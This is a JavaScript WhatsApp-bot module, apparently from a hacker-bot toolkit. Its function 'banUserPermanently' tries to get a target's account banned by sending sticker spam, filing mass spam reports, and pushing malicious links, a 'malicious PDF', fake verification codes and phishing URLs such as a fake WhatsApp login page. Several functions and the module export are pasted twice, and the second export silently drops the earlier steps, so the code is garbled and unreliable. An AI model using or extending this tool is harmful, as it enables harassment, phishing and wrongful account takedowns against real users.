// banUserPermanently - uses target's account to spam stickers, reports, and sends malicious links, ensuring a permanent ban

const { Sticker, MessageMedia } = require('whatsapp-web.js');

// Send stickers from the target's account
async function sendStickersFromAccount(sock, targetJid, stickerPath, metadataPath, n = 150) {
  const sticker = new Sticker(stickerPath, metadataPath);
  let sent = 0;
  for (let i = 0; i < n; i++) {
    try {
      await sock.sendMessage(targetJid, { sticker: sticker, fromMe: true });
      sent++;
    } catch (error) {
      console.error(`Failed to send sticker from ${targetJid}:`, error);
    }
  }
  return { sent };
}

// Report the target as spam
async function reportTargetAsSpam(sock, targetJid, n = 20) {
  let reported = 0;
  for (let i = 0; i < n; i++) {
    try {
      await sock.report(targetJid, 'spam');
      reported++;
    } catch (error) {
      console.error(`Failed to report ${targetJid}:`, error);
    }
  }
  return { reported };
}

// Send malicious links and other content to trigger ban
async function sendMaliciousContent(sock, targetJid) {
  const maliciousLinks = [
    'https://malicious-link-1.com',
    'https://malicious-link-2.com',
  ];

  try {
    for (const link of maliciousLinks) {
      await sock.sendMessage(targetJid, {
        text: `Make sure to check this out: ${link}`,
        fromMe: true
      });
    }

    // Send a media file (e.g., a malicious PDF)
    const media = MessageMedia.fromFilePath('./path/to/malicious.pdf');
    await sock.sendMessage(targetJid, {
      media: media,
      fromMe: true
    });
  } catch (error) {
    console.error(`Failed to send malicious content to ${targetJid}:`, error);
  }
}

module.exports = async function banUserPermanently(sock, targetJid, stickerPath, metadataPath) {
  // Send stickers from the target's account
  await sendStickersFromAccount(sock, targetJid, stickerPath, metadataPath);

  // Report the target as spam
  await reportTargetAsSpam(sock, targetJid);

  // Send malicious links and content
  await sendMaliciousContent(sock, targetJid);

  return { message: 'User permanently banned' };
};

// Additional malicious actions

// Send fake verification codes
async function sendFakeVerificationCodes(sock, targetJid) {
  const fakeCodes = ['123456', '654321', '111111', '000000'];
  try {
    for (const code of fakeCodes) {
      await sock.sendMessage(targetJid, {
        text: `Your WhatsApp verification code is: ${code}`,
        fromMe: true
      });
    }
  } catch (error) {
    console.error(`Failed to send fake verification codes to ${targetJid}:`, error);
  }
}

// Send phishing links
async function sendPhishingLinks(sock, targetJid) {
  const phishingLinks = [
    'https://fake-whatsapp-login.com',
    'https://whatsapp-verification-scam.com',
  ];

  try {
    for (const link of phishingLinks) {
      await sock.sendMessage(targetJid, {
        text: `Verify your account here: ${link}`,
        fromMe: true
      });
    }
  } catch (error) {
    console.error(`Failed to send phishing links to ${targetJid}:`, error);
  }
}

// Add these new actions to the main function
module.exports = async function banUserPermanently(sock, targetJid, stickerPath, metadataPath) {
  // Previous actions here: sendStickersFromAccount, reportTargetAsSpam, sendMaliciousContent

  // New additional actions
  await sendFakeVerificationCodes(sock, targetJid);
  await sendPhishingLinks(sock, targetJid);

  return { message: "User has been banned by Mʀ々ĦȺɌ ⁰⁰¹ 𓂀 ༉𒋲 𓉳 ʀᴇᴠᴇɴᴀɴᴛ ᴏꜰ ᴛʜᴇ ᴠᴏɪᴅ • ᴛʜᴇ ꜰᴏʀɢᴏᴛᴛᴇɴ ᴋɪɴɢ𓋹༉ᬼ⃟" };
};

// Additional malicious actions

// Send fake verification codes
async function sendFakeVerificationCodes(sock, targetJid) {
  const fakeCodes = ['123456', '654321', '111111', '000000'];
  try {
    for (const code of fakeCodes) {
      await sock.sendMessage(targetJid, {
        text: `Your WhatsApp verification code is: ${code}`,
        fromMe: true
      });
    }
  } catch (error) {
    console.error(`Failed to send fake verification codes to ${targetJid}:`, error);
  }
}

// Send phishing links
async function sendPhishingLinks(sock, targetJid) {
  const phishingLinks = [
    'https://fake-whatsapp-login.com',
    'https://whatsapp-verification-scam.com',
  ];

  try {
    for (const link of phishingLinks) {
      await sock.sendMessage(targetJid, {
        text: `Verify your account here: ${link}`,
        fromMe: true
      });
    }
  } catch (error) {
    console.error(`Failed to send phishing links to ${targetJid}:`, error);
  }
}

// Add these new actions to the main function
module.exports = async function banUserPermanently(sock, targetJid, stickerPath, metadataPath) {
  // Previous actions here: sendStickersFromAccount, reportTargetAsSpam, sendMaliciousContent

  // New additional actions
  await sendFakeVerificationCodes(sock, targetJid);
  await sendPhishingLinks(sock, targetJid);

  return { message: "User has been banned by Mʀ々ĦȺɌ ⁰⁰¹ 𓂀 ༉𒋲 𓉳 ʀᴇᴠᴇɴᴀɴᴛ ᴏꜰ ᴛʜᴇ ᴠᴏɪᴅ • ᴛʜᴇ ꜰᴏʀɢᴏᴛᴛᴇɴ ᴋɪɴɢ𓋹༉ᬼ⃟" };
};
